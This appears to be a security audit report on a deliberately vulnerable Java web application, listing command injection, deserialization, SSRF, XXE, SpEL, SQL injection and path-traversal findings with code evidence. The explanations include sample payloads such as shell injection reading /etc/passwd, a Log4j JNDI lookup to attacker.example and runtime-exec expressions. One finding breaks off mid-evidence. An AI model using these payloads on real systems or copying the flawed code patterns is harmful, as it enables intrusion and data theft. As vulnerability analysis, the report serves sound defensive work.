
## src/main/java/org/joychou/RMI/Server.java



### [HIGH] Java RMI Registry Deserialization Due to Missing Security Manager
- **File**: `src/main/java/org/joychou/RMI/Server.java`:20
- **CWE**: CWE-502
- **Evidence**:
```
            Server obj = new Server();
            Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
```
- **Explanation**: The application starts a Java RMI registry on port 1099 and binds a remote object without configuring a Java SecurityManager or any authentication mechanism. Java RMI uses Java serialization for registry operations and remote method invocation. An unauthenticated remote attacker can connect to the exposed registry and send crafted serialized objects to registry operations such as bind/rebind, causing unsafe deserialization. If a suitable deserialization gadget chain is present on the server classpath, this can lead to remote code execution; otherwise it still permits registry manipulation and denial of service.

## src/main/java/org/joychou/controller/CommandInject.java



### [CRITICAL] OS Command Injection in `/codeinject`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The attacker-controlled `filepath` request parameter is concatenated directly into a shell command executed with `sh -c`. An attacker can send a value such as `/tmp;cat /etc/passwd` to break out of the intended `ls` command and execute arbitrary shell commands on the server. The command output is returned in the HTTP response, enabling data exfiltration and full remote code execution.

### [CRITICAL] OS Command Injection via Host Header in `/codeinject/host`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The `Host` HTTP header is taken directly from the request and concatenated into a shell command executed with `sh -c`. An attacker can send a crafted `Host` header such as `localhost;cat /etc/passwd` to inject arbitrary shell commands after the `curl` invocation. The command output is returned to the attacker, resulting in remote code execution and sensitive data disclosure.

## src/main/java/org/joychou/controller/Cors.java



### [HIGH] CORS policy reflects arbitrary Origin with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: An attacker can host a malicious page on any origin and send credentialed requests to `/cors/vuln/origin`. The server reflects the attacker-controlled `Origin` header in `Access-Control-Allow-Origin` and explicitly allows credentials, so the browser permits the attacker's JavaScript to read the response. This can expose sensitive information returned by the endpoint and enables cross-origin theft of authenticated responses.

### [LOW] Permissive CORS wildcard exposes endpoint data to any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint allows any origin to read the response body. Since the response contains personal information (`name` and `phone`), a malicious website can fetch and collect this data. If the endpoint returns sensitive or user-specific data, the wildcard CORS policy makes it directly readable by arbitrary third-party sites.

## src/main/java/org/joychou/controller/Deserialize.java



### [CRITICAL] Unsafe Java Object Deserialization from Cookie
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The application accepts the `rememberMe` cookie from an untrusted client, Base64-decodes it, and deserializes it using a raw `ObjectInputStream`. An attacker can supply a crafted serialized Java object (for example, a Commons Collections gadget chain) in the cookie. During `readObject()`, malicious code can be executed, leading to remote code execution on the server.

### [CRITICAL] Unsafe Jackson Polymorphic Deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
            mapper.writeValueAsString(obj);
```
- **Explanation**: The endpoint accepts an attacker-controlled `payload` parameter and deserializes it into `Object.class` with `enableDefaultTyping()` enabled. This allows the attacker to specify arbitrary Java classes in the JSON payload, potentially instantiating dangerous classes or triggering JNDI/SSRF/RCE gadget chains. This is a known insecure Jackson configuration and can lead to remote code execution.

## src/main/java/org/joychou/controller/Fastjson.java



### [CRITICAL] Unsafe Fastjson deserialization leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
            JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The `/fastjson/deserialize` endpoint accepts an attacker-controlled JSON string from the HTTP request body and passes it directly to `JSON.parseObject` without disabling Fastjson autotype, enabling safe mode, or validating the parsed object. Fastjson autotype allows instantiation of arbitrary classes via the `@type` field. A known gadget such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` can be used to load attacker-supplied bytecode and execute arbitrary Java code, resulting in remote code execution on the server.

## src/main/java/org/joychou/controller/FileUpload.java



### [CRITICAL] Path traversal arbitrary file write in `/file/upload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
            byte[] bytes = file.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The uploaded file name is taken directly from `MultipartFile.getOriginalFilename()` and concatenated with `/tmp/` without sanitization or canonical path validation. An attacker can craft a multipart request with a filename containing path traversal sequences such as `../../../../var/www/html/evil.jsp` or `../../../../etc/cron.d/evil`. `Files.write()` will write attacker-controlled bytes outside `/tmp` and, by default, truncate/overwrite existing files. Depending on process permissions and deployment layout, this can lead to web shell placement, configuration overwrite, cron job creation, or other remote code execution / privilege escalation paths.

### [HIGH] Path traversal arbitrary file write in `/file/upload/picture`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
            byte[] bytes = multifile.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The picture upload endpoint validates only the file suffix and MIME type, but it does not sanitize path separators or `..` sequences in the original filename. An attacker can submit a file named `../../../../var/www/html/evil.jpg` with a valid image suffix and valid image content. The suffix check passes, the image check passes, and the file is written outside `/tmp` to an attacker-selected path ending in an allowed image extension. This allows arbitrary file overwrite outside the intended upload directory and can lead to content injection, defacement, or code execution if the written file is later included, executed, or processed by another component.

### [HIGH] Path traversal arbitrary file deletion in `/file/upload/picture`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```
        String filePath = UPLOADED_FOLDER + fileName;
        File excelFile = convert(multifile);


        // 判断文件后缀名是否在白名单内  校验1
        String[] picSuffixList = {".jpg", ".png", ".jpeg", ".gif", ".bmp", ".ico"};
        boolean suffixFlag = false;
        for (String white_suffix : picSuffixList) {
            if (Suffix.toLowerCase().equals(white_suffix)) {
               

## src/main/java/org/joychou/controller/Jwt.java



### [MEDIUM] Authentication Cookie Missing HttpOnly Flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: The application stores a JWT authentication token in a cookie without setting the `HttpOnly` flag. As a result, client-side JavaScript can read the cookie. If the application contains any XSS vulnerability, an attacker can steal the JWT and reuse it to impersonate the victim user.

## src/main/java/org/joychou/controller/Log4j.java



### [CRITICAL] Log4j JNDI Injection Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The endpoint logs attacker-controlled `token` input directly through Log4j. If the application uses a vulnerable Log4j version with JNDI lookups enabled, a request such as `/log4j?token=${jndi:ldap://attacker.example/Exploit}` can cause Log4j to perform a JNDI lookup. A malicious LDAP/RMI server can return a serialized Java object or malicious class, leading to remote code execution on the server and full application compromise.

## src/main/java/org/joychou/controller/PathTraversal.java



### [CRITICAL] Path Traversal Leading to Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
```
- **Explanation**: The `/path_traversal/vul` endpoint accepts a user-supplied `filepath` parameter and passes it directly to `getImgBase64()`, which creates a `File` object and reads the file contents with `Files.readAllBytes(Paths.get(imgFile))`. No canonicalization, allowlist, or path restriction is performed. An attacker can request paths such as `../../../../../etc/passwd`, absolute paths, or paths to application configuration/source files. The file contents are returned Base64-encoded, enabling arbitrary file disclosure and potentially exposing secrets, credentials, configuration files, or source code.

## src/main/java/org/joychou/controller/QLExpress.java



### [CRITICAL] Expression Injection Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint passes the raw HTTP request body directly into `ExpressRunner.execute` with no sandboxing or method restrictions. An attacker can submit a QLExpress expression that instantiates Java classes and invokes methods, for example using `java.net.URLClassLoader` to load a class from an attacker-controlled URL. This results in arbitrary remote code execution on the server, leading to full system compromise.

## src/main/java/org/joychou/controller/Rce.java



### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:30`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` without validation or allowlisting. An attacker can invoke `/rce/runtime/exec?cmd=/bin/sh -c id` (or another arbitrary executable/argument sequence) to execute operating-system commands with the privileges of the Java process, leading to remote code execution.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:62`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-supplied `cmd` parameter is passed directly to `/bin/sh -c`, which interprets it as a shell command. An attacker can call `/rce/ProcessBuilder?cmd=id` or include shell metacharacters such as `;`, `|`, `&&`, and backticks to execute arbitrary shell commands on the server.

### [CRITICAL] Remote Code Execution via User-Controlled JavaScript Engine Load
- **File**: `src/main/java/org/joychou/controller/Rce.java:94`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` parameter is used to build a JavaScript `load()` call that is evaluated by the scripting engine. An attacker can supply a URL containing malicious JavaScript, such as `java.lang.Runtime.getRuntime().exec(...)`, causing the server to fetch and execute attacker-controlled code. This can also be used as a blind SSRF vector because the server retrieves an arbitrary URL chosen by the attacker.

### [CRITICAL] Unsafe SnakeYAML Deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:110`
- **CWE**: CWE-502
- **Evidence**:
```
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses SnakeYAML’s default unsafe constructor, which allows arbitrary Java object instantiation from YAML input. An attacker can submit a crafted YAML payload that instantiates dangerous classes, such as a `URLClassLoader` loading a remote malicious JAR, resulting in remote code execution.

### [CRITICAL] Groovy Code Injection via GroovyShell.evaluate
- **File**: `src/main/java/org/joychou/controller/Rce.java:126`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` parameter is passed directly to `GroovyShell.evaluate()`. An attacker can send Groovy code such as `"open -a Calculator".execute()` or `Runtime.getRuntime().exec("id")`, causing the application to execute arbitrary commands on the server.

## src/main/java/org/joychou/controller/SQLI.java



### [CRITICAL] SQL Injection via JDBC Statement String Concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:65
- **CWE**: CWE-89
- **Evidence**:
```
            Statement statement = con.createStatement();
            String sql = "select * from users where username = '" + username + "'";
            logger.info(sql);
            ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a `Statement`. An attacker can supply SQL metacharacters such as `' OR '1'='1' --` or `UNION SELECT` payloads to alter the query logic, bypass authentication, or exfiltrate database contents including the `users` table and password fields.

### [CRITICAL] SQL Injection via Misused PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:149
- **CWE**: CWE-89
- **Evidence**:
```
            String sql = "select * from users where username = '" + username + "'";
            PreparedStatement st = con.prepareStatement(sql);

            logger.info(st.toString());
            ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL string is constructed through unsafe concatenation before the statement is prepared. Because no parameter placeholders (`?`) are used, the attacker-controlled `username` value is embedded directly into the SQL query, allowing SQL injection with the same impact as the vulnerable `Statement` endpoint.

### [CRITICAL] SQL Injection via MyBatis Username Query
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:183
- **CWE**: CWE-89
- **Evidence**:
```
    @GetMapping("/mybatis/vuln01")
    public List<User> mybatisVuln01(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln01(username);
    }
```
- **Explanation**: The endpoint forwards attacker-controlled `username` input directly to a MyBatis mapper method documented as vulnerable. If the mapper uses `${}` interpolation or otherwise concatenates the parameter into SQL, an attacker can inject SQL to read or modify database data.

### [CRITICAL] SQL Injection via MyBatis LIKE Query
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:193
- **CWE**: CWE-89
- **Evidence**:
```
    @GetMapping("/mybatis/vuln02")
    public List<User> mybatisVuln02(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln02(username);
    }
```
- **Explanation**: The `username` parameter is passed to a MyBatis mapper method documented as vulnerable. Because the query uses a `LIKE` pattern, unsanitized input can break out of the intended string literal and inject SQL, enabling data exfiltration or query manipulation.

### [CRITICAL] SQL Injection via MyBatis ORDER BY Parameter
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:203
- **CWE**: CWE-89
- **Evidence**:
```
    @GetMapping("/mybatis/orderby/vuln03")
    public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(sort);
    }
```
- **Explanation**: The `sort` parameter is supplied by the user and passed to a MyBatis mapper method documented as vulnerable. ORDER BY clauses often require dynamic SQL; if the mapper interpolates `sort` directly, an attacker can inject SQL fragments such as `id desc--` or boolean-based payloads to alter query execution and extract data.

### [MEDIUM] Sensitive Credential Logging
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:74
- **CWE**: CWE-532
- **Evidence**:
```
                String res_pwd = rs.getString("password");
                String info = String.format("%s: %s\n", res_name, res_pwd);
                result.append(info);
                logger.info(info);
```
- **Explanation**: The application logs query results containing usernames and passwords. If logs are accessible to attackers, exposed through log aggregation systems, or mishandled by operators, credentials can be recovered. The same pattern appears in multiple methods in this controller.

## src/main/java/org/joychou/controller/SSRF.java



### [CRITICAL] Server-Side Request Forgery via Unvalidated URL Parameter
- **File**: `src/main/java/org/joychou/controller/SSRF.java:46`
- **CWE**: CWE-918
- **Evidence**:
```
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to `HttpUtils.URLConnection()` without validation. An attacker can supply arbitrary URLs, including `file://`, `http://127.0.0.1`, internal network addresses, cloud metadata endpoints, or other supported protocols such as `jar:` or `netdoc:`. This can lead to local file disclosure, internal service access, port scanning, and potentially remote code execution depending on the internal services exposed.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in HttpURLConnection Endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:89`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The user-controlled `url` parameter is passed directly to `HttpUtils.HttpURLConnection()` without any protocol, host, or IP validation. An attacker can force the server to make HTTP requests to internal hosts, localhost services, or cloud metadata endpoints, resulting in internal service interaction, data leakage, or port scanning.

### [CRITICAL] Server-Side Request Forgery and Arbitrary File Read via URL.openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:130`
- **CWE**: CWE-918
- **Evidence**:
```
            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
```
- **Explanation**: The `url` parameter is used to create a `URL` object and call `openStream()` without validating the protocol or destination. An attacker can request `file:///etc/passwd` or other local files, causing the server to read local content and stream it back in the HTTP response. The same endpoint can also be used to reach internal HTTP services and cloud metadata endpoints.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in HTTP Async Client Endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:267`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpAsyncClients()` without validation. An attacker can cause the application to issue outbound HTTP requests to arbitrary destinations, including internal network services and localhost, enabling SSRF attacks and internal service probing.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in RestTemplate Endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:281`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The user-supplied `url` is passed to `httpService.RequestHttpBanRedirects()` without validation. Even if redirects are disabled, the application can still be forced to issue HTTP requests to attacker-chosen internal hosts, localhost services, or cloud metadata endpoints, resulting in SSRF.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in RestTemplate Redirect Endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:289`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttp()` without validation. An attacker can make the server request internal or cloud metadata endpoints. If redirects are followed, the attack surface is further expanded because an external URL may redirect to an internal target.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in Hutool HTTP GET Endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:300`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtil.get()` without validation. An attacker can cause the server to perform arbitrary HTTP GET requests to internal services, localhost, or cloud metadata endpoints, leading to SSRF and potential data exposure.

### [HIGH] SSRF Bypass via DNS Rebinding after Pre-request URL Validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:314`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is validated by `SecurityUtil.checkSSRFWithoutRedirect()` and then requested separately by `HttpUtil.get()`. This creates a time-of-check/time-of-use race condition. An attacker can use DNS rebinding so the hostname resolves to a safe external IP during validation and then resolves to an internal IP during the actual request. The SSRF check can be bypassed, allowing access to internal services or cloud metadata.

## src/main/java/org/joychou/controller/SSTI.java



### [CRITICAL] Server-Side Template Injection in Apache Velocity Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:27`
- **CWE**: CWE-1336
- **Evidence**:
```
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate()` without sanitization or sandboxing. An attacker can supply a malicious Velocity template expression to invoke arbitrary Java APIs, such as `Runtime.getRuntime().exec(...)`, resulting in remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java



### [CRITICAL] Spring Expression Language (SpEL) Injection Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` parameter is directly parsed and evaluated as a Spring Expression Language expression using a default evaluation context that permits type references and method invocation. An attacker can submit expressions such as `T(java.lang.Runtime).getRuntime().exec('calc')` or similar OS command payloads, causing arbitrary code execution on the server with the privileges of the Java process.

### [CRITICAL] Spring Expression Language (SpEL) Injection Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: User-controlled input is parsed with `TemplateParserContext` and evaluated against a `StandardEvaluationContext`, which enables full SpEL capabilities including type references, constructors, and method invocation. An attacker can provide a template expression such as `#{T(java.lang.Runtime).getRuntime().exec('calc')}` to execute arbitrary operating system commands, resulting in remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java



### [MEDIUM] Open Redirect via Spring MVC redirect prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into Spring’s `redirect:` prefix and used as the target of an HTTP redirect. An attacker can supply an attacker-controlled external URL, causing the application to redirect users to a malicious site. This can be used for phishing, credential harvesting, or bypassing trust/referrer restrictions.

### [MEDIUM] Open Redirect via Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/setHeader")
@ResponseBody
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The `url` parameter is taken from the request and placed directly into the `Location` header of a 301 response without validation. An attacker can redirect users to arbitrary external URLs, enabling phishing attacks, malicious site redirects, and abuse of the trusted application domain.

### [MEDIUM] Open Redirect via response.sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/sendRedirect")
@ResponseBody
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without validation. This allows an attacker to trigger a 302 redirect to any external URL, facilitating phishing, malicious redirects, and abuse of user trust in the application.

## src/main/java/org/joychou/controller/XSS.java



### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response without HTML encoding or output sanitization. If the response is rendered as HTML, an attacker can craft a URL containing JavaScript or HTML payloads, causing them to execute in the victim’s browser. This can lead to session hijacking, credential theft, phishing, or malicious actions performed in the context of the victim’s authenticated session.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }

    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `/stored/store` endpoint stores attacker-controlled input directly in a cookie without validation or encoding. The `/stored/show` endpoint later reads that cookie and returns it directly in the response. If the response is rendered as HTML, the payload is executed whenever the victim accesses the show endpoint, resulting in stored XSS. This allows persistent execution of malicious scripts in the victim’s browser context.

## src/main/java/org/joychou/controller/XStreamRce.java



### [CRITICAL] Unsafe XStream Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The `/xstream` endpoint reads raw XML from the HTTP request body and passes it directly to `XStream.fromXML()`. Because `AnyTypePermission.ANY` is enabled, XStream will deserialize arbitrary Java types from attacker-controlled XML. An attacker can craft malicious XML using gadget classes available on the application classpath to instantiate dangerous objects, leading to remote code execution or full application compromise.

## src/main/java/org/joychou/controller/XXE.java



### [HIGH] XXE via unsafe XMLReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
              XMLReader xmlReader = XMLReaderFactory.createXMLReader();
              xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled XML with an XMLReader that does not disable DOCTYPE declarations or external entity resolution. An attacker can submit a malicious DOCTYPE containing an external general entity, such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an HTTP URL, causing the server to read local files, make outbound requests (SSRF), or trigger entity-expansion denial of service.

### [HIGH] XXE via unsafe JDOM2 SAXBuilder parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
              SAXBuilder builder = new SAXBuilder();
              // org.jdom2.Document document
              builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The endpoint builds a JDOM2 document from attacker-controlled XML without disabling DOCTYPE or external entities. An attacker can use external entities to cause SSRF, local file access, or XML entity expansion DoS.

### [HIGH] XXE via unsafe dom4j SAXReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
              SAXReader reader = new SAXReader();
              // org.dom4j.Document document
              reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The endpoint reads attacker-controlled XML using dom4j SAXReader with default settings. External entities are not disabled, so a crafted XML payload can trigger local file disclosure, SSRF, or entity-expansion DoS.

### [HIGH] XXE via unsafe SAXParser parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
              SAXParserFactory spf = SAXParserFactory.newInstance();
              SAXParser parser = spf.newSAXParser();
              parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The endpoint creates a SAXParser from the default SAXParserFactory and parses attacker-controlled XML without disabling DOCTYPE or external entity processing. An attacker can inject external entities to perform SSRF, read local files, or cause denial of service.

### [HIGH] XXE via unsafe Digester parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
              Digester digester = new Digester();
              digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled XML using Digester without disabling DOCTYPE or external entities. A malicious XML payload can cause external entity resolution, leading to SSRF, local file access, or entity-expansion DoS.

